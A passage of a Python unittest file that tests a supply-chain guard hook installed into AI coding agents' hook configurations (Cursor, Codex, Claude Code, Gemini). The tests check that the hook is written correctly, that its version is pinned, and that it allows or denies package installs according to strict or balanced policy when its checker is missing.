        self.c.install_guard("cursor", ["uvx"], False)
        d = json.loads((self.home / ".cursor" / "hooks.json").read_text())
        self.assertEqual(d["version"], 1)
        e = d["hooks"]["beforeShellExecution"][0]
        self.assertIn("check-install.sh", e["command"])
        self.assertTrue(e["command"].endswith(" cursor"))

    def test_guard_script_fails_open_and_pins_version(self):
        self.c.install_guard("codex", ["/opt/uvx", "--from", "git+https://github.com/x/y@v9", "sourcematch-mcp"],
                             False)
        s = (self.home / ".sourcematch" / "hooks" / "check-install.sh").read_text()
        self.assertIn('--format "$fmt"', s)
        self.assertIn("@v9", s)
        self.assertIn('[ -x "/opt/uvx" ] || cant_check', s)  # missing uvx -> follows the policy
        # runs without uvx: must exit 0 quietly for a non-install command and for an install
        for cmd in ("git status", "pip install requests"):
            r = subprocess.run(["sh", str(self.home / ".sourcematch" / "hooks" / "check-install.sh"), "cursor"],
                               input=json.dumps({"command": cmd}), capture_output=True, text=True)
            self.assertEqual(r.returncode, 0)
            self.assertEqual(json.loads(r.stdout)["permission"], "allow")

    def test_guards_follow_policy_when_the_check_cannot_run(self):
        import stat
        fake = self.home / "uvx-broken"
        fake.write_text("#!/bin/sh\nexit 3\n")
        fake.chmod(fake.stat().st_mode | stat.S_IEXEC)
        event = {"tool_name": "Bash", "tool_input": {"command": "pip install requests"}, "command": "pip install requests"}
        root = Path(__file__).resolve().parent.parent
        for uvx in ("/nonexistent/uvx", str(fake)):
            self.c.install_guard("codex", [uvx, "--from", "x", "sourcematch-mcp"], False)
            guard = self.home / ".sourcematch" / "hooks" / "check-install.sh"
            for fmt in ("claude", "gemini", "cursor"):
                for mode, denied in (("strict", True), ("balanced", False)):
                    env = {**os.environ, "SOURCEMATCH_POLICY": mode, "HOME": str(self.home)}
                    r = subprocess.run(["sh", str(guard), fmt], input=json.dumps(event), capture_output=True,
                                       text=True, env=env, cwd=self.home)
                    out = json.loads(r.stdout)
                    deny = (out.get("hookSpecificOutput", {}).get("permissionDecision") == "deny"
                            or out.get("decision") == "deny" or out.get("permission") == "deny")
                    self.assertEqual(deny, denied, (uvx, fmt, mode, out))
        # the Claude Code plugin's own script behaves the same with uv absent from PATH
        env = {"PATH": "/usr/bin:/bin", "HOME": str(self.home), "SOURCEMATCH_POLICY": "strict"}
        r = subprocess.run(["sh", str(root / "plugin/hooks/check-install.sh")], input=json.dumps(event),
                           capture_output=True, text=True, env=env, cwd=self.home)
        if "uvx" not in subprocess.run(["sh", "-c", "command -v uvx"], capture_output=True, text=True,
                                       env=env).stdout:
            self.assertEqual(json.loads(r.stdout)["hookSpecificOutput"]["permissionDecision"], "deny")

    def test_never_touches_unparseable_hooks_file(self):
        f = self.home / ".codex" / "hooks.json"
        f.parent.mkdir(parents=True)
        f.write_text("// my notes\n{}")
        self.assertIn("skipped", self.c.install_guard("codex", ["uvx"], False))
        self.assertEqual(f.read_text(), "// my notes\n{}")


if __name__ == "__main__":
    unittest.main(verbosity=1)
